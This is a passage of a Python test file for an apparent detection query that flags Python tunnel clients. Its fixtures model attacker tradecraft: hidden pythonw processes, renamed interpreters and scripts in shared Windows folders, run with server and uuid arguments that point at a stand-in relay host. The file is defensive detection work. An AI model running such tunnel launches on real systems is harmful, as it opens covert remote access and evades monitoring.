    (PYTUN_PF + "python.exe", rf"python -u C:\ProgramData\ArcserveUDP\a.py {PYTUN_ARGS}", PYTUN_HIGH),
    (PYTUN_PF + "python.exe", rf'python -X utf8 "C:/Users/Public/my dir/a.pyw" {PYTUN_ARGS}', PYTUN_HIGH),
    (r"\ProgramData\miniconda3\pythonw.exe", rf"pythonw.exe C:\Users\Public\a.py {PYTUN_ARGS}", PYTUN_HIGH),
    # no window, any folder but Program Files
    (r"\Users\bob\AppData\Local\k3jd92msa\pythonw.exe", f"pythonw.exe nn.py {PYTUN_ARGS}", PYTUN_HIDDEN),
    # renamed interpreter
    (r"\Users\Public\svc\updater.exe", rf'"C:\Users\Public\svc\updater.exe" "C:\Users\Public\svc\client.py" {PYTUN_ARGS}', PYTUN_RENAMED),
    (r"\Users\bob\AppData\Roaming\u.exe", f"u.exe -u -W ignore client.pyc {PYTUN_ARGS}", PYTUN_RENAMED),
    (r"\Users\bob\u.exe", f"u.exe client.pyz {PYTUN_ARGS}", PYTUN_RENAMED),  # zipped application
    # same arguments without a second sign
    (PYTUN_PF + "python.exe", f"python client.py {PYTUN_ARGS}", PYTUN_MED),
    (r"\Program Files\Vendor Agent\pythonw.exe", rf'"C:\Program Files\Vendor Agent\pythonw.exe" -m agent {PYTUN_ARGS}', PYTUN_MED),
    (PYTUN_DEV + "python.exe", f"python.exe client.py {PYTUN_ARGS}", PYTUN_MED),
    (r"\ProgramData\miniconda3\python.exe", f"python client.py {PYTUN_ARGS}", PYTUN_MED),
    # weak signal: runtime or script in the folder
    (PYTUN_PUB + "pythonw.exe", "pythonw.exe client.py", PYTUN_LOW),
    (r"\ProgramData\CommvaultCompleteBackup\pythonw.exe", "pythonw.exe a.py -c conf.ini", PYTUN_LOW),
    (PYTUN_PF + "pythonw.exe", r'"C:\Program Files\Python314\pythonw.exe" "C:\Users\Public\x y\a.py"', PYTUN_LOW),
    (PYTUN_PF + "pythonw3.14.exe", r"pythonw3.14.exe -B \\?\C:\ProgramData\x\a.pyw", PYTUN_LOW),
    (r"\ProgramData\miniconda3\pythonw.exe", r"pythonw.exe C:\ProgramData\other\a.py", PYTUN_LOW),
    (r"\ProgramData\miniconda3x\pythonw.exe", "pythonw.exe a.py", PYTUN_LOW),
    (PYTUN_PF + "pythonw.exe", r"pythonw.exe C:\Users\Public\a.pyzw", PYTUN_LOW),
    (PYTUN_PUB + "pythonw.exe", "", PYTUN_LOW),  # no command line recorded
    (PYTUN_PUB + "pythonw.exe", "pythonw.exe client.py --server relay.example.net", PYTUN_LOW),
]
PYTUN_BENIGN = [
    # one argument, or a longer one that only starts the same
    *[(PYTUN_DEV + "pythonw.exe", "pythonw.exe app.py " + a) for a in (
        "--server db.example.net", f"--uuid {PYTUN_ID}", f"--server-name x --uuid {PYTUN_ID}", "--server x --uuid-file a.txt",
        f"--no-server x --uuid {PYTUN_ID}", f"--server --uuid {PYTUN_ID}", "--server x --uuid", f"server x uuid {PYTUN_ID}")],
    # not Python: vendor agent, shells and launchers (the Python child makes its own event)
    (r"\Program Files\Vendor\agent.exe", f"agent.exe {PYTUN_ARGS}"),
    (r"\Program Files\Vendor\agent.exe", f"agent.exe run plugin.py {PYTUN_ARGS}"),
    (r"\Program Files\Vendor\agent.exe", f"agent.exe --plugin=foo.py {PYTUN_ARGS}"),  # an option, not a script
    *[(r"\Program Files\Vendor\agent.exe", f"agent.exe {p}server=relay.example.net {p}uuid={PYTUN_ID} plugin.py") for p in ("-", "--")],
    (r"\Windows\System32\cmd.exe", rf"cmd.exe /c pythonw client.py {PYTUN_ARGS}"),
    (r"\Windows\System32\cmd.exe", rf'cmd /c "C:\Users\Public\python\pythonw.exe C:\Users\Public\python\client.py {PYTUN_ARGS}"'),
    (r"\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", rf"powershell -NoProfile .\client.py {PYTUN_ARGS}"),
    (r"\Windows\System32\schtasks.exe", rf'schtasks /create /tn x /tr "pythonw.exe client.py {PYTUN_ARGS}"'),
    (r"\Program Files\Notepad++\notepad++.exe", r'notepad++.exe "C:\Users\Public\client.py"'),
    # weak signal: vendor agents, virtual environments, conda, a shared path that is only an argument
    (r"\Program Files\Vendor Agent\pythonw.exe", r'"C:\Program Files\Vendor Agent\pythonw.exe" "C:\Program Files\Vendor Agent\agent.py" --conf C:\ProgramData\Vendor\conf.py'),
    (r"\Program Files (x86)\Vendor\pythonw.exe", r"pythonw.exe -m agent --log C:\ProgramData\Vendor\a.log"),
    (r"\Program Files (x86)\Vendor\pythonw.exe", r"pythonw.exe -m agent C:\ProgramData\Vendor\plugin.py"),
    (PYTUN_DEV + "pythonw.exe", r"C:\Users\dev\proj\.venv\Scripts\pythonw.exe gui.py"),
    (r"\Users\dev\ProgramData\pythonw.exe", r"pythonw.exe C:\Users\dev\ProgramData\gui.py"),
    (r"\Users\Publicity\pythonw.exe", r"pythonw.exe C:\Users\Publicity\gui.py"),
    (r"\ProgramData\Anaconda3\pythonw.exe", r"C:\ProgramData\Anaconda3\pythonw.exe C:\ProgramData\Anaconda3\cwp.py C:\ProgramData\Anaconda3"),
    # an editor opening a shared file, and command lines that only name the script
    (PYTUN_PF + "pythonw.exe", r'"C:\Program Files\Python314\pythonw.exe" "C:\Program Files\Python314\Lib\idlelib\idle.pyw" -e "C:\Users\Public\notes.py"'),
    *[(r"\Program Files\x\x.exe", f"x.exe {p} client.py {PYTUN_ARGS}") for p in ("run", "add", "h python", "run img python")],
    # python with a console from a shared folder, no arguments of interest
    (r"\ProgramData\Vendor\python.exe", r"python.exe C:\ProgramData\Vendor\agent.py"),
]


def test_python_tunnel_cql_attacks():
    for image, cmd, want in PYTUN_ATTACKS:
        got = pytun(image, cmd)
        assert got == want, (image, cmd, got, want)


def test_python_tunnel_cql_benign():
    for image, cmd in PYTUN_BENIGN:
        got = pytun(image, cmd)
        assert got is None, (image, cmd, got)
    assert pytun(PYTUN_PUB + "pythonw.exe", f"pythonw.exe client.py {PYTUN_ARGS}", platform="Lin") is None


def test_python_tunnel_cql_approved_server():
    args = f"--server agent-hub.corp.example --uuid {PYTUN_ID}"
    assert pytun(PYTUN_PF + "python.exe", "python agent.py " + args) is None
    assert pytun(r"\Users\bob\u.exe", "u.exe agent.py " + args) is None
    assert pytun(PYTUN_PF + "python.exe", "python agent.py " + args.replace("example", "example.net")) == PYTUN_MED
    assert pytun(PYTUN_PUB + "pythonw.exe", "pythonw.exe agent.py " + args) == PYTUN_LOW  # the folder still counts


def test_python_tunnel_cql_output():
    src = _read(PYTUN_CQL)
    _pin(src, "| groupBy([ComputerName, Severity, Finding], function=[count(as=ExecCount), min(@timestamp, as=FirstSeen), max(@timestamp, as=LastSeen), "  # UserName may be empty: not a key
              "collect([UserName, Server, ParentBaseFileName, GrandParentBaseFileName, ImageFileName, CommandLine], limit=10)])")
    assert src.rstrip().endswith("| sort(Severity, order=asc, type=string, limit=20000)")  # Severity is text


if __name__ == "__main__":
    failed = 0
    for name, fn in list(globals().items()):
        if name.startswith("test_"):
            try:
                fn()
                print("PASS", name)
            except AssertionError as e:
                failed += 1
                print("FAIL", name, e)
    raise SystemExit(failed)
